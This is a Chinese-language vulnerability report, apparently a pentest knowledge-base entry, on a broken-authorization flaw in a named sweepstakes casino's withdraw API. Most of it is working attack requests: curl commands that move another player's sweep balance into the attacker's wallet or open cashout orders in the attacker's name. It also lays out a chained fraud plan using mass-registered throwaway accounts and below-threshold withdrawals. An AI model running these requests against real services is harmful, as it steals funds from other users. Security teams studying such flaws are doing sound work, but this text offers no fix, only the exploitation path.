# sweep-stake 提现 player_id 未校验归属 → 跨账号盗取 sweep 余额

目标：https://api.officialultrapanda.com
入口：POST /api/v1/sweep-stake/withdraw（上游 BONA / gch 钱包）

## 1. 账本模型（先分清，否则会误判）

- 主钱包：GET /api/v1/balance —— 可提现余额。
- sweep 钱包：GET /api/v1/sweep-stake/balance —— 上游 provider 侧 SC 余额，按 provider_id 分账户。
- 两者通过 POST /api/v1/sweep-stake/withdraw 的 mode 字段打通：
  - mode=transfer → 从 sweep 钱包转入主钱包，即时可用（本次资金盗取路径）
  - mode=cashout  → 从 sweep 钱包发起出款单，SC 被锁定，status=pending 待管理端审批

## 2. 身份与参数获取

```http
GET /api/v1/sweep-stake/players/me HTTP/1.1
Host: api.officialultrapanda.com
Authorization: Bearer <B_JWT>
```

```json
{"data":[{"_id":"...","player_id":"<B_PLAYER_ID>","provider_id":"gch_s_1","password":"<B_PLAYER_ID>"}]}
```

判据：player_id 是短码（7 位左右），provider_id 形如 gch_s_*（同一 provider 下跨用户可复用，
因此攻击者只要知道 player_id 即可构造请求）。

## 3. 给受害者 sweep 钱包充值（制造可观测余额）

```http
POST /api/v1/sweep-stake/deposit HTTP/1.1
Authorization: Bearer <B_JWT>
Content-Type: application/json

{"amount":2,"currency":"sc"}
```

```json
201 {"success":true,"message":"Deposit successful",
     "data":{"player_id":"<B_PLAYER_ID>","status":"completed",
             "responseData":{"wallet":{"amount":"2","balance":"2","currency":"sc"}}}}
```

## 4. 越权利用 A：mode=transfer（他人 sweep → 自己主钱包）

```bash
curl -s -X POST 'https://api.officialultrapanda.com/api/v1/sweep-stake/withdraw' \
  -H "Authorization: Bearer <A_JWT>" \
  -H 'Content-Type: application/json' \
  -d '{"amount":0.5,"currency":"sc","mode":"transfer",
       "provider_id":"<B_PROVIDER_ID>","player_id":"<B_PLAYER_ID>"}'
```

```json
201 {"success":true,"message":"Transfer to main wallet successful",
     "data":{"userId":"<A_USER_ID>","player_id":"<B_PLAYER_ID>","amount":0.5,
             "status":"completed","confirmed":true,
             "responseData":{"wallet":{"balance":"1.5"}}}}
```

判据三件套（缺一不算）：
1. 响应 data.userId == 攻击者 A 的 userId，而 data.player_id == 受害者 B；
2. status=completed、confirmed=true；
3. 事后 A 的 GET /api/v1/balance 增加 0.5、B 的 sweep 余额减少 0.5、B 的主钱包不变。

## 5. 越权利用 B：mode=cashout（用他人余额建立自己的出款单）

```bash
curl -s -X POST 'https://api.officialultrapanda.com/api/v1/sweep-stake/withdraw?mode=cashout' \
  -H "Authorization: Bearer <A_JWT>" \
  -H 'Content-Type: application/json' \
  -d '{"amount":0.5,"currency":"sc","mode":"cashout",
       "provider_id":"<B_PROVIDER_ID>","player_id":"<B_PLAYER_ID>"}'
```

```json
201 {"success":true,
     "message":"Cashout request submitted and SC locked pending admin approval",
     "data":{"userId":"<A_USER_ID>","player_id":"<B_PLAYER_ID>",
             "amount":0.5,"status":"pending"}}
```

受害者 sweep 余额再次下降（1.5 → 1），出款单归属攻击者 A，等待管理员放款。

## 6. 阴性对照（证明 player_id 直传上游、无归属判断）

```bash
# 不存在的 player_id
-d '{"amount":0.5,"currency":"sc","mode":"transfer","provider_id":"gch_s_1","player_id":"zzzzzzz"}'
# → 400 {"success":false,"message":"...","error":"BONA_WITHDRAW_ERROR ... user does not exist: player: zzzzzzz"}
```

错误信息直接引用请求体里的值 ⇒ 服务端未做"该 player_id 是否属于当前 JWT 用户"的查询，
而是把 player_id 原样传给上游钱包。换成自己的 player_id 则正常扣自己余额，属正向基线。

## 7. 与主提现接口串联（完整资金链）

同目标的 POST /api/v1/withdraw 缺失 min_amount=$50 / 首充前置 / KYC 校验（见知识库
officialultrapanda-withdraw-missing-min-amount-firstdeposit）。串联后：

1. 批量注册小号（临时邮箱，无需 captcha/KYC，各得 $2 赠金）；
2. 小号 A 用自己的 JWT + 他人 player_id 把受害者 sweep SC 用 mode=transfer 收进 A 的主钱包；
3. A 直接 POST /api/v1/withdraw 建低于门槛的 pending 提现单，走 automated=true 通道。

## 8. 边界与未完成项

- mode=transfer 的入账已用双侧余额变化证实（主钱包真实增加）。
- mode=cashout 只验证到"创建 pending 出款单 + 受害者 SC 被锁定"，**未验证管理端实际放款、未拿到资金到账证据**。
- 本次未验证单笔/日限额与风控阈值上限，评估影响时按"实测到的这条 transfer 路径"报，不要外推到已到账。
